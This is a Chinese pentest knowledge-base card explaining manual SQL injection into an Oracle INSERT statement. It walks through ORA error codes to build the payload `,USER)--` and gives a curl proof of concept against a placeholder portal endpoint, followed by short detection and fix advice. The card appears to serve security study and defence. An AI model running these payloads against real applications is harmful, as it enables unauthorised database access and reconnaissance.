---
id: web-generic-sqli-oracle-insert-statement-error-guided-builtin-user-sysdate
title: Oracle INSERT 语句注入的手工构造：以 ORA-00917/ORA-01756/ORA-00936 报错为向导，,-- 注释掉余下值，,USER)-- 闭合 VALUES 用内置函数 USER/SYSDATE 回显
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-insert-injection-error-guided-payload-construction
tags:
- sqli
- oracle
- insert
- error-based
- manual-injection
- plsql
- builtin-function
- code-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-20T23:34:27+08:00'
  notes: 已对照原文与图18/图19核对：SQL*Plus 的 INSERT 报错参照（ORA-00917/ORA-01756）、curl 报错推进序列（00917→01756→00936→00917→,USER)-- 成功回显 PORTAL_USER）与原文一致；原文未给受影响版本，未设 affected_versions。top 候选 oracle-error-functions-compendium 等为其它技巧，非同一条链。未实测。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-insert-statement-error-guided-builtin-user-sysdate/
draft: false
kb_aliases:
- Oracle INSERT 注入
- Oracle insert 手工注入
- ORA-00917 ORA-01756 ORA-00936
- Oracle 插入注入 内置函数回显
- ',USER)--'
- Oracle 报错引导注入
---

## 一句话结论

在 Oracle 的 INSERT 语句注入点（原文为 mod_owa + PL/SQL 的 `add_request`，经 dbms_assert 绕过进入），UNION/WHERE 等常规手法不适用（没有结果集返回）。但可用 Oracle 报错当向导一步步拼：先 `,` 得 `ORA-01756`、再 `--` 注释得 `ORA-00936`、加 `USER` 得 `ORA-00917`、最后补 `)` → `,USER)--` 闭合 VALUES，插入成功并在返回的 HTML 表里显示数据库用户 `PORTAL_USER`。内置函数 `USER`、`SYSDATE` 等可用来收集系统信息。

## 原理

- **注入点在 INSERT 的 VALUES 里**：常规 `' or 1=1` 被 dbms_assert 拦（ORA-06502）；绕过（在 `p_email` 传单个 `'`）后第一个错误是 `ORA-00917: missing comma`。INSERT 语句不回显结果集，所以把 Oracle 内置函数写进 VALUES——`USER`、`SYSDATE` 的结果随插入的行一起被查询/显示（此例插入后页面立刻把新行渲染进 Open Requests 表）。
- **原文用 SQL*Plus 自测的 Oracle INSERT 错误参照**（图 18：`create table poc (col1 varchar2(10), col2 varchar2(10))`）：
  - `insert into poc values ('a' 'b')` → `ORA-00917: missing comma`
  - `insert into poc values ('a', 'b';` → `ORA-00917: missing comma`
  - `insert into poc vlaues ('a', 'b );` → `ORA-01756: quoted string not properly terminated`
- **报错推进序列**（图 19 的 curl 序列；`p_email` 固定为 `'`）：
  1. `p_description=BATMAN` → `ORA-00917: missing comma`（缺逗号）
  2. `p_description=,` → `ORA-01756: quoted string not properly terminated`（补了逗号，但字符串未闭合；不能再用 `'` 去闭合，会被 dbms_assert 拦）
  3. `p_description=,--` → `ORA-00936: missing expression`（用 `--` 注释掉后面的引号/括号，但缺表达式）
  4. `p_description=,USER--` → `ORA-00917: missing comma`（补上 USER，还缺右括号）
  5. `p_description=,USER)--` → 成功：返回 HTML 表，Email 列 `,`、Description 列 `PORTAL_USER`（USER 函数的结果）
- **要点**：`--`（Oracle 行注释）把模板尾部的引号/括号注释掉，再用 `)` 把 VALUES 闭合；报错码（00917/01756/00936）是判断"缺什么"的直接反馈。

## 触发条件

- 有 Oracle SQL 注入点且位于 INSERT 语句的值列表里（原例经 dbms_assert 绕过到达）。
- 应用把数据库错误（ORA 错误码/消息）回显到响应。
- 插入后的数据能被读回（此例插入后立即返回新行的 HTML 表；或看后台/查询页）。

## 利用步骤

1. 确认注入点在 INSERT：绕过保护后第一个错误是 `ORA-00917`。
2. 按报错逐项补齐：加 `,` 试（ORA-01756 → 说明字符串未闭合）；用 `--` 把尾部注释掉（ORA-00936 → 缺表达式）；填 `USER`（ORA-00917 → 缺逗号或括号）；补 `)` → 成功。
3. 最终 payload：`p_email='` 与 `p_description=,USER)--`。
4. 返回的 HTML 表里 Description 列显示 `PORTAL_USER`（当前数据库用户）。把 `USER` 换成 `SYSDATE` 或子查询表达式可继续收集信息（原文称下一篇展开）。
5. 无回显时可结合 Oracle 报错函数把结果带进错误信息（见关联的报错函数卡）。

## PoC

```bash
# 最终 payload：p_email='  +  p_description=,USER)--
curl "http://<target>/pls/public/portal.pkg_service_requests.add_request?p_request_type=Message&p_requestor=Batman&p_email='&p_description=,USER)--"
# 返回 HTML 表新行：Type=Message / Name=Batman / Email=, / Description=PORTAL_USER

# 报错推进序列（p_email 固定为 '）：
#   p_description=BATMAN   -> ORA-00917: missing comma
#   p_description=,        -> ORA-01756: quoted string not properly terminated
#   p_description=,--      -> ORA-00936: missing expression
#   p_description=,USER--  -> ORA-00917: missing comma
#   p_description=,USER)-- -> 成功
```

## 变体与关联

- 前置：[[web-generic-sqli-oracle-dbms-assert-enquote-literal-single-quote-bypass]]（dbms_assert 单引号绕过）。
- 相关：[[web-generic-sqli-oracle-error-functions-compendium]]、[[pentest-recon-oracle-injection-version-user-privilege-enumeration]]、[[web-generic-sqli-insert-visible-field-function-readback]]（INSERT 注入把函数结果写进可见字段回读）。
- 变体：把 `USER` 换成 `SYSDATE`、其它内置函数/子查询；无回显时用报错函数；Oracle 行注释用 `--`（MySQL 的 `#` 不适用）。

## 检测与防御

- 修复：参数化/绑定变量，不用 dbms_assert 拼接；升级 dbms_assert。
- 检测：同一接口连环出现 ORA-00917 / ORA-01756 / ORA-00936；参数里出现 `,--`、`)--`、`USER--`；插入后出现 `PORTAL_USER` 类数据库用户名。
- 应用不应把数据库错误回显到响应。
